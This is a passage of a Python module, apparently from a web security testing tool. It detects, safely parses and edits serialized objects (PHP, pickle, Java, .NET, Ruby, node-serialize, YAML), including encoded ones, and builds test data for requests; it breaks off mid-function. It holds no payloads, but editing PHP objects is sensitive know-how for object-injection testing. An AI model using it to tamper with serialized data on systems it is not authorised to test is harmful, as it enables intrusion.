"""Serialized objects as text: recognise and read them, edit PHP ones, build test data for the others.

NOTHING HERE IS EVER LOADED. PHP is read by the parser below, a pickle through ``pickletools.genops`` (which lists the opcodes
and runs none of them), the rest by its bytes. No ``pickle.loads``, ``Unpickler``, ``yaml.load``, ``eval`` or ``exec``
(tests/test_serialized.py looks for them). What comes in is untrusted: size, depth and number of values are limited, and what
cannot be read raises ``SerialError``. Built data is text and bytes for a request; nothing here sends or runs it."""
from __future__ import annotations

import base64
import gzip
import itertools
import json
import pickletools
import re
import struct
import zlib
from collections import Counter
from typing import Any, Iterator, Optional
from urllib.parse import quote, quote_plus, unquote_to_bytes

MAX_INPUT = 1 << 20         # bytes, also of what a gzip layer unpacks to
MAX_LAYERS = 6
MAX_DEPTH = 100
MAX_VALUES = 20_000         # of a PHP value
MAX_OPS = 200_000           # opcodes of a pickle
MAX_ROWS = 2000             # lines of the tree that are given back ...
MAX_SHOWN = 2_000_000       # ... and characters in them
MAX_TEXT = 2000             # characters shown of one value
MAX_NAMES = 100
MAX_DELAY_S = 20

FORMATS = {"php": "PHP serialize", "pickle": "Python pickle", "java": "Java object stream", "dotnet": ".NET BinaryFormatter",
           "viewstate": ".NET LosFormatter (ViewState)", "ruby": "Ruby Marshal", "node": "node-serialize", "yaml": "YAML object tags"}
NOTES = {
    "trailing": "Data follows the end of the value; it is kept as it is.",
    "viewstate_mac": "A ViewState usually ends in a MAC: after a change the server refuses it unless you know its key.",
    "external": "Only recognised here. Build the payload with a tool of your own and send its Base64 text in the parameter, or its raw "
                "bytes with send_request's body_base64.",
    "calls": "Loading this data calls the functions listed under calls.",
    "custom_refs": "It holds a class with its own format (C:) and references (r: / R:): check the reference numbers after an edit.",
}


class SerialError(ValueError):
    """What cannot be read, edited or built, in both languages of the UI."""

    def __init__(self, en: str, tr: str) -> None:
        super().__init__(en)
        self.tr = tr


def _text(b: bytes) -> str:
    """Bytes for a human: UTF-8, any other byte as \\xNN."""
    return b.decode("utf-8", "backslashreplace")


def _safe(s: str) -> str:
    """A text JSON can carry (a pickle may hold half a surrogate pair)."""
    return s.encode("utf-8", "backslashreplace").decode("utf-8")


def _clip(s: str, n: int = MAX_TEXT) -> str:
    return s if len(s) <= n else s[:n] + f"... ({len(s)} characters)"


def _walk(row, kids, root) -> Iterator[dict]:
    """The lines of a tree, parents first. ``kids(node)``: its (what ``row`` needs to know, node) one after the other, so that
    nothing is made for lines that nobody asks for."""
    line = row(root, [], "", None)
    yield line
    open_ = [(line["path"], kids(root, ()), (id(root),))]
    while open_:
        path, rest, above = open_[-1]
        step = next(rest, None)
        if step is None:
            open_.pop()
            continue
        name, key, extra, node = step
        line = row(node, [*path, key], name, extra)
        yield line
        if len(above) < MAX_DEPTH + 2:
            open_.append((line["path"], kids(node, above), (*above, id(node))))


# -- PHP -----------------------------------------------------------------------------------------------
class _Php:
    """One PHP value. ``num`` keeps a number as it was written, so that what is not edited goes back byte for byte."""
    __slots__ = ("kind", "num", "data", "cls", "items", "plus", "target")

    def __init__(self, kind: str, num: bytes = b"", data: bytes = b"", cls: bytes = b"", items=None, plus: bytes = b"") -> None:
        self.kind, self.num, self.data, self.cls, self.items, self.plus = kind, num, data, cls, items, plus
        self.target: Optional[_Php] = None

    def become(self, other: "_Php") -> None:
        for a in self.__slots__:
            setattr(self, a, getattr(other, a))


_PHP_START = re.compile(rb'(?:N;|b:[01];|[id]:[-+.\dIN]|[sS]:\+?\d+:"|a:\+?\d+:\{|[OCE]:\+?\d+:"|[rR]:\d+;)')
_PHP_KINDS = {b"s": "string", b"S": "escaped", b"O": "object", b"C": "custom", b"E": "enum"}


class _PhpReader:
    def __init__(self, data: bytes) -> None:
        self.d, self.i, self.n = data, 0, 0
        self.slots: list[_Php] = []             # what r:N / R:N count: every value but keys and R itself

    def fail(self, en: str, tr: str) -> SerialError:
        return SerialError(f"not valid PHP serialize at byte {self.i}: {en}", f"geçerli PHP serialize değil, {self.i}. bayt: {tr}")

    def take(self, rx: bytes) -> "re.Match[bytes]":
        m = re.compile(rx).match(self.d, self.i)
        if not m:
            raise self.fail(f"unexpected {_text(self.d[self.i:self.i + 12])!r}", f"beklenmeyen {_text(self.d[self.i:self.i + 12])!r}")
        self.i = m.end()
        return m

    def counted(self, end: bytes) -> tuple[bytes, bytes]:
        """(sign, bytes) of ``5:"abcde"`` and what must follow."""
        m = self.take(rb'(\+?)(\d{1,10}):"')
        n, at = int(m[2]), self.i
        if self.d[at + n:at + n + 1 + len(end)] != b'"' + end:
            raise self.fail(f"the length {n} does not fit the text", f"{n} uzunluğu metne uymuyor")
        self.i = at + n + 1 + len(end)
        return m[1], self.d[at:at + n]

    def value(self, depth: int = 0, key: bool = False) -> _Php:
        self.n += 1
        if depth > MAX_DEPTH or self.n > MAX_VALUES:
            raise self.fail("too deep or too many values", "çok derin ya da çok fazla değer")
        t = self.d[self.i:self.i + 1]
        if key and t not in (b"i", b"s", b"S"):
            raise self.fail("a key must be an integer or a string", "anahtar tam sayı ya da metin olmalı")
        slot = len(self.slots)
        if not key and t != b"R":
            self.slots.append(None)             # its number comes before those of the values in it
        node = self.body(t, depth)
        if not key and t != b"R":
            self.slots[slot] = node
        return node

    def body(self, t: bytes, depth: int) -> _Php:
        if t == b"N":
            self.take(rb"N;")
            return _Php("null")
        if t == b"b":
            return _Php("bool", num=self.take(rb"b:([01]);")[1])
        if t == b"i":
            return _Php("int", num=self.take(rb"i:([-+]?\d{1,40});")[1])
        if t == b"d":
            return _Php("float", num=self.take(rb"d:([-+]?(?:\d+\.?\d*|\.\d+)(?:[eE][-+]?\d+)?|[-+]?INF|NAN);")[1])
        if t in (b"r", b"R"):
            return _Php("ref" if t == b"R" else "sameobject", num=self.take(rb"[rR]:(\d{1,10});")[1])
        if t == b"a":
            count = int(self.take(rb"a:\+?(\d{1,10}):\{")[1])
            return _Php("array", items=self.pairs(count, depth))
        self.take(rb"[sSOCE]:")
        kind = _PHP_KINDS[t]
        if kind == "escaped":
            return self.escaped_string()
        if kind == "string":
            return _Php("string", data=self.counted(b";")[1])
        if kind == "enum":
            return _Php("enum", data=self.counted(b";")[1])
        plus, cls = self.counted(b":")
        n = int(self.take(rb"\+?(\d{1,10}):\{")[1])
        if kind == "object":
            return _Php("object", cls=cls, plus=plus, items=self.pairs(n, depth))
        data = self.d[self.i:self.i + n]
        self.i += n
        self.take(rb"\}")
        return _Php("custom", cls=cls, plus=plus, data=data)

    def escaped_string(self) -> _Php:
        n = int(self.take(rb'\+?(\d{1,10}):"')[1])
        at, out = self.i, bytearray()
        while len(out) < n:
            if self.d[self.i:self.i + 1] == b"\\":
                out += bytes.fromhex(self.take(rb"\\([0-9A-Fa-f]{2})")[1].decode("ascii"))
            elif self.i < len(self.d):
                out.append(self.d[self.i])
                self.i += 1
            else:
                break
        written = self.d[at:self.i]
        self.take(rb'";')
        return _Php("escaped", num=written, data=bytes(out))

    def pairs(self, count: int, depth: int) -> list:
        out = []
        for _ in range(count):
            key = self.value(depth + 1, key=True)
            out.append((key, self.value(depth + 1)))
        self.take(rb"\}")
        return out


def _php_read(data: bytes) -> tuple[_Php, bytes]:
    """(the value, what follows it)."""
    r = _PhpReader(data)
    root = r.value()
    todo = [root]
    while todo:
        node = todo.pop()
        if node.kind in ("ref", "sameobject"):
            if not 0 < int(node.num) <= len(r.slots):
                raise SerialError(f"a reference points to value {int(node.num)}, which does not exist",
                                  f"bir referans olmayan bir değeri gösteriyor: {int(node.num)}")
            node.target = r.slots[int(node.num) - 1]
        todo += [v for _k, v in node.items or ()]
    return root, data[r.i:]


def _php_write(root: _Php) -> bytes:
    numbers: dict[int, int] = {}

    def number(node: _Php) -> None:
        if node.kind != "ref":
            numbers[id(node)] = len(numbers) + 1
        for _k, v in node.items or ():
            number(v)
    number(root)
    out: list[bytes] = []

    def write(node: _Php) -> None:
        k = node.kind
        if k == "null":
            out.append(b"N;")
        elif k in ("bool", "int", "float"):
            out.append(k.replace("float", "d")[:1].encode() + b":" + node.num + b";")
        elif k == "string":
            out.append(b's:%d:"%s";' % (len(node.data), node.data))
        elif k == "escaped":
            out.append(b'S:%d:"%s";' % (len(node.data), node.num))
        elif k == "enum":
            out.append(b'E:%d:"%s";' % (len(node.data), node.data))
        elif k in ("ref", "sameobject"):
            if id(node.target) not in numbers:
                raise SerialError("a reference (r: / R:) points to a value that this edit removes",
                                  "bir referans (r: / R:) bu düzenlemenin sildiği bir değeri gösteriyor")
            out.append((b"R" if k == "ref" else b"r") + b":%d;" % numbers[id(node.target)])
        elif k == "custom":
            out.append(b'C:%s%d:"%s":%d:{%s}' % (node.plus, len(node.cls), node.cls, len(node.data), node.data))
        else:
            out.append(b"a:%d:{" % len(node.items) if k == "array" else
                       b'O:%s%d:"%s":%d:{' % (node.plus, len(node.cls), node.cls, len(node.items)))
            for key, v in node.items:
                write(key)
                write(v)
            out.append(b"}")
    write(root)
    return b"".join(out)


def _php_name(key: _Php) -> tuple[bytes, str, bytes]:
    """(name, visibility, declaring class) of a property key: ``\\0*\\0x`` is protected, ``\\0Class\\0x`` private."""
    raw = key.num if key.kind == "int" else key.data
    if raw[:1] == b"\0" and (end := raw.find(b"\0", 1)) > 0:
        return raw[end + 1:], "protected" if raw[1:end] == b"*" else "private", raw[1:end]
    return raw, "public", b""


def _php_key(name, visibility: str, cls: bytes) -> _Php:
    raw = name if isinstance(name, bytes) else name.encode("utf-8", "surrogatepass")
    if visibility not in ("public", "protected", "private"):
        raise SerialError("visibility must be public, protected or private", "görünürlük public, protected ya da private olmalı")
    return _Php("string", data={"public": raw, "protected": b"\0*\0" + raw}.get(visibility, b"\0" + cls + b"\0" + raw))


def _array_key(name: str) -> _Php:
    """PHP turns ``"5"`` into the integer key 5, not ``"05"``."""
    if re.fullmatch(r"0|-?[1-9]\d{0,17}", name):
        return _Php("int", num=name.encode())
    return _Php("string", data=name.encode("utf-8", "surrogatepass"))


_CLASS = re.compile(r"[A-Za-z_\\\x80-\U0010ffff][\w\\\x80-\U0010ffff]*")


def _class_name(name: Any) -> bytes:
    if not isinstance(name, str) or len(name) > 1000 or not _CLASS.fullmatch(name):
        raise SerialError(f"not a PHP class name: {_clip(str(name), 60)!r}", f"PHP sınıf adı değil: {_clip(str(name), 60)!r}")
    return name.encode("utf-8", "surrogatepass")


def _int_node(v: int) -> _Php:
    if not -(1 << 63) <= v < 1 << 63:
        raise SerialError("an integer must fit 64 bits", "tam sayı 64 bite sığmalı")
    return _Php("int", num=b"%d" % v)


def _float_node(v: float) -> _Php:
    text = "NAN" if v != v else "INF" if v == float("inf") else "-INF" if v == float("-inf") else repr(v)
    return _Php("float", num=text.removesuffix(".0").encode())


def _php_from(value: Any, depth: int = 0) -> _Php:
    """JSON as a PHP value. An object with ``"@class"`` is an instance; its other keys are the fields, ``"private:x"`` and
    ``"protected:x"`` with that visibility."""
    if depth > MAX_DEPTH:
        raise SerialError("the value is nested too deeply", "değer çok derin iç içe")
    if value is None:
        return _Php("null")
    if isinstance(value, bool):
        return _Php("bool", num=b"%d" % value)
    if isinstance(value, int):
        return _int_node(value)
    if isinstance(value, float):
        return _float_node(value)
    if isinstance(value, str):
        return _Php("string", data=value.encode("utf-8", "surrogatepass"))
    if isinstance(value, list):
        return _Php("array", items=[(_Php("int", num=b"%d" % i), _php_from(v, depth + 1)) for i, v in enumerate(value)])
    if isinstance(value, dict):
        if "@class" not in value:
            return _Php("array", items=[(_array_key(str(k)), _php_from(v, depth + 1)) for k, v in value.items()])
        cls, items = _class_name(value["@class"]), []
        for k, v in value.items():
            if k != "@class":
                vis, _, name = k.partition(":")
                key = _php_key(name, vis, cls) if vis in ("private", "protected") else _php_key(k, "public", cls)
                items.append((key, _php_from(v, depth + 1)))
        return _Php("object", cls=cls, items=items)
    raise SerialError(f"cannot write a {type(value).__name__}", f"yazılamayan tür: {type(value).__name__}")


def _php_typed(kind: str, value: Any) -> _Php:
    """``value`` as the type that was asked for; without one the type it has in JSON."""
    try:
        if kind == "":
            return _php_from(value)
        if kind == "null":
            return _Php("null")
        if kind == "bool":
            word = str(value).strip().lower()
            if word not in ("true", "false", "1", "0"):
                raise ValueError
            return _Php("bool", num=b"1" if word in ("true", "1") else b"0")
        if kind == "int":
            return _int_node(int(value if isinstance(value, (int, str)) else str(value)))
        if kind == "float":
            return _float_node(float(value))
        if kind == "string":
            return _php_from(value if isinstance(value, str) else json.dumps(value, ensure_ascii=False))
        if kind == "json":
            return _php_from(json.loads(value) if isinstance(value, str) else value)
    except SerialError:
        raise
    except (ValueError, TypeError, OverflowError, RecursionError):
        raise SerialError(f"the value is no {kind}", f"değer {kind} türünde değil")
    raise SerialError(f"unknown type {_clip(kind, 40)!r}; use string, int, float, bool, null or json",
                      f"bilinmeyen tür {_clip(kind, 40)!r}; string, int, float, bool, null ya da json kullan")


def _find(node: _Php, step: str) -> Optional[int]:
    """Which item of ``node`` a step of a path names: by its exact key, else by its name without the visibility. Of two equal
    keys PHP keeps the last."""
    exact = [i for i, (k, _v) in enumerate(node.items) if _text(k.num if k.kind == "int" else k.data) == step]
    if exact:
        return exact[-1]
    named = [i for i, (k, _v) in enumerate(node.items) if _text(_php_name(k)[0]) == step]
    if len({node.items[i][0].data for i in named}) > 1:
        raise SerialError(f"more than one field is named {step!r}: use the path that reading the data shows for it",
                          f"birden çok alanın adı {step!r}: okuma sonucundaki yolu kullan")
    return named[-1] if named else None


def _php_edit(root: _Php, edit: dict) -> str:
    """Apply one edit; what it did: changed | added | removed | renamed."""
    path = [str(p) for p in edit.get("path") or ()]
    node, parent, at = root, None, None
    for n, step in enumerate(path):
        if node.items is None:
            raise SerialError(f"{path[n - 1] if n else 'the value'!r} holds no fields", f"{path[n - 1] if n else 'değer'!r} alan içermiyor")
        parent, at = node, _find(node, step)
        if at is None:
            if n < len(path) - 1 or edit.get("remove") or edit.get("class_name"):
                raise SerialError(f"no field at {' > '.join(path[:n + 1])}", f"alan yok: {' > '.join(path[:n + 1])}")
            break
        node = node.items[at][1]
    if edit.get("remove"):
        if parent is None:
            raise SerialError("the outermost value cannot be removed", "en dıştaki değer silinemez")
        del parent.items[at]
        return "removed"
    if name := edit.get("class_name"):
        if node.kind not in ("object", "custom"):
            raise SerialError("only an object has a class name", "yalnız nesnenin sınıf adı vardır")
        old, node.cls = node.cls, _class_name(name)
        node.items = node.items and [(_php_key(_php_name(k)[0], "private", node.cls) if _php_name(k)[1:] == ("private", old) else k, v)
                                     for k, v in node.items]
        return "renamed"
    new = _php_typed(str(edit.get("type") or ""), edit.get("value"))
    visibility = edit.get("visibility")
    if path and at is None:
        parent.items.append((_php_key(path[-1], visibility or "public", parent.cls) if parent.kind == "object" else _array_key(path[-1]), new))
        return "added"
    node.become(new)            # in place: a reference elsewhere goes on pointing to it
    if visibility and parent is not None and parent.kind == "object" and _php_name(parent.items[at][0])[1] != visibility:
        parent.items[at] = (_php_key(_php_name(parent.items[at][0])[0], visibility, parent.cls), node)
    return "changed"


_PHP_SHOWN = {"escaped": "string", "sameobject": "ref"}


def _php_row(node: _Php, path: list, name: str, key: Optional[tuple]) -> dict:
    row = {"path": path, "name": name, "type": _PHP_SHOWN.get(node.kind, node.kind)}
    if key and key[0] != "public":
        row["visibility"] = key[0]
        if key[1]:
            row["declared_by"] = _clip(key[1], 300)
    if node.cls:
        row["class"] = _clip(_text(node.cls), 300)
    if node.items is not None:
        row["count"] = len(node.items)
    elif node.kind in ("string", "escaped", "enum", "custom"):
        whole = _text(node.data)
        row |= {"value": _clip(whole), "bytes": len(node.data)} | ({"cut": True} if len(whole) > MAX_TEXT else {})
    elif node.kind == "bool":
        row["value"] = "true" if node.num == b"1" else "false"
    elif node.kind != "null":
        row["value"] = node.num.decode("ascii")
    return row


def _php_kids(node: _Php, _above: tuple) -> Iterator[tuple]:
    split = [_php_name(k) if node.kind == "object" else (k.num if k.kind == "int" else k.data, "public", b"") for k, _v in node.items or ()]
    times = Counter(name for name, _vis, _cls in split)
    for (k, v), (name, vis, cls) in zip(node.items or (), split):
        shown = _text(name)
        yield shown, _text(k.data) if times[name] > 1 and k.kind != "int" else shown, (
            vis, _text(cls) if vis == "private" and cls != node.cls else ""), v


def _php_all(root: _Php) -> Iterator[_Php]:
    todo = [root]
    while todo:
        node = todo.pop()
        yield node
        todo += [v for _k, v in reversed(node.items or ())]


# -- Python pickle ---------------------------------------------------------------------------------------
class _Py:
    """What a pickle would make, as a drawing of it. ``items``: [(name, _Py)]. Shared and never copied: a pickle can name one
    value a million times, and itself."""
    __slots__ = ("kind", "text", "cls", "items")

    def __init__(self, kind: str, text: str = "", cls: str = "", items=None) -> None:
        self.kind, self.text, self.cls, self.items = kind, text, cls, items


_PY_VALUES = {"INT": "int", "BININT": "int", "BININT1": "int", "BININT2": "int", "LONG": "int", "LONG1": "int", "LONG4": "int",
              "STRING": "string", "BINSTRING": "string", "SHORT_BINSTRING": "string", "UNICODE": "string", "SHORT_BINUNICODE": "string",
              "BINUNICODE": "string", "BINUNICODE8": "string", "BINBYTES": "bytes", "SHORT_BINBYTES": "bytes", "BINBYTES8": "bytes",
              "BYTEARRAY8": "bytes", "FLOAT": "float", "BINFLOAT": "float", "NONE": "null", "NEWTRUE": "bool", "NEWFALSE": "bool"}
_PY_NEW = {"EMPTY_LIST": "list", "EMPTY_DICT": "dict", "EMPTY_SET": "set", "EMPTY_TUPLE": "tuple"}
_PY_MARKED = {"LIST": "list", "TUPLE": "tuple", "FROZENSET": "set"}
_MARK = _Py("mark")
_TOO_MANY = "too many opcodes"
_BROKEN = (ValueError, IndexError, KeyError, struct.error, EOFError, OverflowError, UnicodeError)


def _py_scalar(op: str, arg: Any) -> _Py:
    kind = _PY_VALUES[op]
    if kind == "null":
        return _Py("null")
    if kind == "bool" or isinstance(arg, bool):
        return _Py("bool", "true" if arg or op == "NEWTRUE" else "false")
    if kind == "bytes":
        return _Py("bytes", _text(bytes(arg)))
    if kind == "int" and arg.bit_length() > 4096:
        return _Py("int", f"(an integer of {arg.bit_length()} bits)")
    return _Py(kind, _safe(str(arg)))


def _pickle_read(data: bytes) -> dict:
    """{"root", "protocol", "names": globals, "calls": [(name, arguments)], "strings", "pairs": string items of dicts, "end",
    "error"}. After an error the parts before it count: a loader runs them before it fails."""
    stack: list[_Py] = []
    memo: dict[int, _Py] = {}
    out: dict = {"root": None, "protocol": 0, "names": {}, "calls": [], "strings": [], "pairs": [], "end": None, "error": None, "ops": set()}

    def to_mark() -> list[_Py]:
        at = len(stack) - 1
        while stack[at] is not _MARK:
            at -= 1
            if at < 0:
                raise IndexError("no mark")
        got = stack[at + 1:]
        del stack[at:]
        return got

    def pop() -> _Py:
        if stack[-1] is _MARK:
            raise IndexError("a mark where a value is due")
        return stack.pop()

    def named(name: str) -> _Py:
        out["names"][name] = None
        return _Py("global", name)

    def call(fn: _Py, args: list[_Py], kind: str = "call") -> _Py:
        name = fn.text or _clip(f"{fn.cls}({', '.join(a.text or a.cls or a.kind for _n, a in (fn.items or ())[:5])})", 300)      # getattr(x, y)(...)
        if kind == "call" and name in ("copy_reg._reconstructor", "copyreg._reconstructor") and args and args[0].text:
            kind, name, args = "object", args[0].text, []
        if kind == "call" and len(out["calls"]) < MAX_NAMES:
            out["calls"].append((name, args))
        return _Py(kind, cls=name, items=[(str(n), a) for n, a in enumerate(args)])

    def put(target: _Py, new: list[tuple[str, _Py]]) -> None:
        if target.items is None:
            target.items = []
        target.items += new

    def entries(flat: list[_Py]) -> list[tuple[str, _Py]]:
        got = [(k.text or k.kind, v) for k, v in zip(flat[::2], flat[1::2])]
        out["pairs"] += [(k, v.text) for k, v in got if v.kind in ("string", "bytes")]
        return got

    n = 0
    try:
        for opcode, arg, pos in pickletools.genops(data):
            op, n = opcode.name, n + 1
            out["ops"].add(op)
            if n > MAX_OPS:
                raise ValueError(_TOO_MANY)
            if op == "PROTO":
                out["protocol"] = arg
            elif op == "STOP":
                out["root"], out["end"] = pop(), pos + 1
            elif op == "MARK":
                stack.append(_MARK)
            elif op in _PY_VALUES:
                stack.append(v := _py_scalar(op, arg))
                if v.kind in ("string", "bytes"):
                    out["strings"].append(v.text)
            elif op in _PY_NEW:
                stack.append(_Py(_PY_NEW[op], items=[]))
            elif op in _PY_MARKED:
                stack.append(_Py(_PY_MARKED[op], items=[(str(i), v) for i, v in enumerate(to_mark())]))
            elif op == "DICT":
                stack.append(_Py("dict", items=entries(to_mark())))
            elif op in ("TUPLE1", "TUPLE2", "TUPLE3"):
                got = [pop() for _ in range(int(op[-1]))][::-1]
                stack.append(_Py("tuple", items=[(str(i), v) for i, v in enumerate(got)]))
            elif op in ("APPEND", "APPENDS", "ADDITEMS"):
                got = [pop()] if op == "APPEND" else to_mark()
                put(stack[-1], [("", v) for v in got])
            elif op in ("SETITEM", "SETITEMS"):
                got = [pop(), pop()][::-1] if op == "SETITEM" else to_mark()
                put(stack[-1], entries(got))
            elif op == "POP":
                stack.pop()
            elif op == "POP_MARK":
                to_mark()
            elif op == "DUP":
                stack.append(stack[-1])
            elif op == "GLOBAL":
                stack.append(named(_safe(arg).replace(" ", ".", 1)))
            elif op == "STACK_GLOBAL":
                name, module = pop(), pop()
                stack.append(named(f"{module.text}.{name.text}"))
            elif op == "INST":
                stack.append(call(named(_safe(arg).replace(" ", ".", 1)), to_mark()))
            elif op == "OBJ":
                fn, *args = to_mark()
                stack.append(call(fn, args))
            elif op == "REDUCE":
                args, fn = pop(), pop()
                stack.append(call(fn, [v for _n, v in args.items or ()]))
            elif op in ("NEWOBJ", "NEWOBJ_EX"):
                extra = [pop()] if op == "NEWOBJ_EX" else []
                args, fn = pop(), pop()
                stack.append(call(fn, [v for _n, v in args.items or ()] + extra, "object"))
            elif op == "BUILD":
                state = pop()
                put(stack[-1], [("(state)", state)])
            elif op in ("PUT", "BINPUT", "LONG_BINPUT"):
                memo[int(arg)] = stack[-1]
            elif op == "MEMOIZE":
                memo[len(memo)] = stack[-1]
            elif op in ("GET", "BINGET", "LONG_BINGET"):
                stack.append(memo[int(arg)])
            elif op in ("PERSID", "BINPERSID"):
                stack.append(_Py("persistent id", _safe(str(arg)) if op == "PERSID" else pop().text))
            elif op.startswith("EXT"):
                stack.append(_Py("extension", str(arg)))
            elif op == "NEXT_BUFFER":
                stack.append(_Py("buffer"))
    except _BROKEN as exc:
        out["error"] = _safe(str(exc)) or type(exc).__name__
    return out


_PY_TELLING = {"GLOBAL", "INST", "STACK_GLOBAL"}
_PY_CONTAINER = {"MARK", "EMPTY_LIST", "EMPTY_DICT", "EMPTY_TUPLE", "EMPTY_SET"}


def _is_pickle(data: bytes) -> bool:
    """Protocol 2 and up begin with 0x80. The older ones are text: one that ends properly and holds a container, or names a
    global (it runs as soon as it is read, whatever comes later)."""
    if data[:1] == b"\x80":
        return data[1:2] in (b"\2", b"\3", b"\4", b"\5")
    if data[:1] not in (b"c", b"(", b"]", b"}", b")", b"i"):
        return False
    p = _pickle_read(data)
    return bool(p["ops"] & _PY_TELLING and p["names"]) or p["end"] is not None and not data[p["end"]:].strip() and bool(p["ops"] & _PY_CONTAINER)


def _py_row(node: _Py, path: list, name: str, holds_itself: Optional[bool]) -> dict:
    row: dict = {"path": path, "name": name, "type": node.kind}
    if node.cls:
        row["class"] = _clip(node.cls, 300)
    if node.text or node.kind in ("string", "bytes"):
        row["value"] = _clip(node.text)
    if node.items is not None:
        row["count"] = len(node.items)
        if holds_itself:
            row["value"] = "(a value that holds itself)"
    return row


def _py_kids(node: _Py, above: tuple) -> Iterator[tuple]:
    if id(node) not in above:
        for i, (k, v) in enumerate(node.items or ()):
            name = _clip(k or str(i), 200)
            yield name, name, id(v) in above or v is node, v


# -- the others: what their bytes show ---------------------------------------------------------------------
_JAVA_CLASS = re.compile(rb"r(?=([\0-\3])(.))", re.S)
_JAVA_NAME = re.compile(rb"[\w.$\[;/\-]+")
_BINARY_HEADER = re.compile(rb"\0.{4}\xff\xff\xff\xff\x01\0\0\0\0\0\0\0", re.S)
_DOTNET_CLASS = re.compile(rb"[\4\5].{4}([\1-\x7f]|[\x80-\xff][\1-\x0f])(?=[A-Za-z_<])", re.S)
_DOTNET_LIBRARY = re.compile(rb"\x0c.{4}([\1-\x7f]|[\x80-\xff][\1-\x0f])(?=[A-Za-z_])", re.S)
_RUBY_CLASS = re.compile(rb"(?:[oSuUeC]:|[cmM])([\6-\x7f])(?=[A-Z])")
_RUBY_START = re.compile(rb"\x04\x08(?:[0TF]\Z|[i\[{}\"/:;IocmMSuUeCfld])")
_NODE_MARK = "_$$ND_FUNC$$_"
_YAML_TAG = re.compile(r"(?:^|(?<=[\s\[{,:\-?]))(?:!<(tag:[^>\s]{3,200})>|(!(?:!(?:python|ruby|perl|php|java|javax|System)[/.:]|!(?:[A-Za-z_]\w*\.)+[A-Za-z_]"
                       r"|(?:ruby|python|php|perl)/)[^\s,\[\]{}]{0,200}))", re.M)
_YAML_PLAIN = re.compile(r"!!python/(?:none|bool|bytes|str|unicode|int|long|float|complex|list|tuple|dict)$")


def _once(names: Iterator[str]) -> list[str]:
    return list(itertools.islice(dict.fromkeys(_clip(n, 300) for n in names), MAX_NAMES))


def _java_names(d: bytes) -> Iterator[str]:
    for m in _JAVA_CLASS.finditer(d):
        at, n = m.end() + 2, m[1][0] << 8 | m[2][0]
        name = d[at:at + n]
        if n and _JAVA_NAME.fullmatch(name) and len(d) > at + n + 8 and d[at + n + 8] < 0x20:      # the UID and the flags
            yield _text(name)
    for m in re.finditer(rb"\x7d\0\0\0([\1-\x20])", d):                                                 # the interfaces of a proxy
        at = m.end()
        for _ in range(m[1][0]):
            n = int.from_bytes(d[at:at + 2], "big")
            if not n or not _JAVA_NAME.fullmatch(d[at + 2:at + 2 + n]):
                break
            yield _text(d[at + 2:at + 2 + n])
            at += 2 + n


def _dotnet_names(d: bytes) -> Iterator[str]:
    for rx, after in ((_DOTNET_CLASS, True), (_DOTNET_LIBRARY, False)):
        for m in rx.finditer(d):
            n = m[1][0] if len(m[1]) == 1 else m[1][0] - 128 + (m[1][1] << 7)
            name = d[m.end():m.end() + n]
            if len(name) == n > 2 and name.isascii() and name.decode("ascii").isprintable() and (
                    not after or int.from_bytes(d[m.end() + n:m.end() + n + 4], "little") < 1000):
                yield _clip(_text(name), 300)


def _ruby_names(d: bytes) -> Iterator[str]:
    for m in _RUBY_CLASS.finditer(d):
        name = d[m.end():m.end() + m[1][0] - 5]
        if re.fullmatch(rb"[A-Z]\w*(?:::[A-Z]\w*)*", name):
            yield _text(name)


def _json(d: bytes) -> Any:
    try:
        return json.loads(d)
    except (ValueError, RecursionError):
        return None


def _json_row(node: Any, path: list, name: str, _extra) -> dict:
    row: dict = {"path": path, "name": name}
    if isinstance(node, (dict, list)):
        return row | {"type": "object" if isinstance(node, dict) else "array", "count": len(node)}
    if isinstance(node, str) and node.startswith(_NODE_MARK):
        return row | {"type": "function", "value": _clip(_safe(node[len(_NODE_MARK):])), "called": node.rstrip("; \t\r\n").endswith(")")}
    return row | {"type": {str: "string", bool: "bool", type(None): "null"}.get(type(node), "number"),
                  "value": _clip(_safe(node if isinstance(node, str) else json.dumps(node)))}


def _json_kids(node: Any, _above: tuple) -> Iterator[tuple]:
    for k, v in node.items() if isinstance(node, dict) else enumerate(node) if isinstance(node, list) else ():
        name = _clip(_safe(str(k)), 200)
        yield name, name, None, v


# -- recognising it, also inside Base64, URL encoding and gzip -------------------------------------------------
def detect(d: bytes) -> Optional[str]:
    """The format these bytes are in, by how they begin (``FORMATS``)."""
    if d[:4] == b"\xac\xed\0\5":
        return "java"
    if _BINARY_HEADER.match(d):
        return "dotnet"
    if d[:2] == b"\xff\1" and len(d) > 2:
        return "viewstate"
    if _RUBY_START.match(d):
        return "ruby"
    if d[:1] == b"\x80":
        return "pickle" if _is_pickle(d) else None
    d = d.lstrip(b" \t\r\n")
    if _PHP_START.match(d):
        return "php"
    if d[:1] in (b"{", b"[") and b"$ND_FUNC$$_" in d and isinstance(_json(d), (dict, list)):
        return "node"
    if b"!" in d and any(not _YAML_PLAIN.fullmatch(t) for t in _yaml_tags(d)):
        return "yaml"
    return "pickle" if _is_pickle(d) else None


def _yaml_tags(d: bytes) -> list[str]:
    try:
        text = d.decode("utf-8")
    except UnicodeDecodeError:
        return []
    return _once(m[1] or m[2] for m in _YAML_TAG.finditer(text))


_BASE64 = re.compile(rb"[A-Za-z0-9+/_\-]+={0,2}")


def _unzip(d: bytes, wbits: int, most: int) -> Optional[bytes]:
    z = zlib.decompressobj(wbits)
    try:
        out = z.decompress(d, most + 1)
    except zlib.error:
        return None
    if len(out) > most:
        raise SerialError(f"it unpacks to more than {most} bytes", f"açılınca {most} bayttan büyük")
    return out or None


def _peel(d: bytes, most: int) -> Iterator[tuple[str, bytes]]:
    """What the bytes are when one wrapping is taken off: (its name, the bytes in it)."""
    if d[:2] == b"\x1f\x8b" and (out := _unzip(d, 31, most)):
        yield "gzip", out
    elif d[:1] == b"\x78" and len(d) > 2 and (d[0] << 8 | d[1]) % 31 == 0 and (out := _unzip(d, 15, most)):
        yield "zlib", out
    if re.search(rb"%[0-9A-Fa-f]{2}", d):
        # a form (and PHP's setcookie) writes a space as "+"; Base64 in it has a "+" of its own
        if b"+" in d and b"%20" not in d and detect(spaced := unquote_to_bytes(d.replace(b"+", b" "))):
            yield "form", spaced
        yield "url", unquote_to_bytes(d)
    text = b"".join(d.split())
    if len(text) >= 4 and _BASE64.fullmatch(text) and len(text.rstrip(b"=")) % 4 != 1:
        plain = text.rstrip(b"=")
        url = b"-" in plain or b"_" in plain
        name = ("base64url" if url else "base64") + ("" if len(text) % 4 == 0 else "-unpadded")
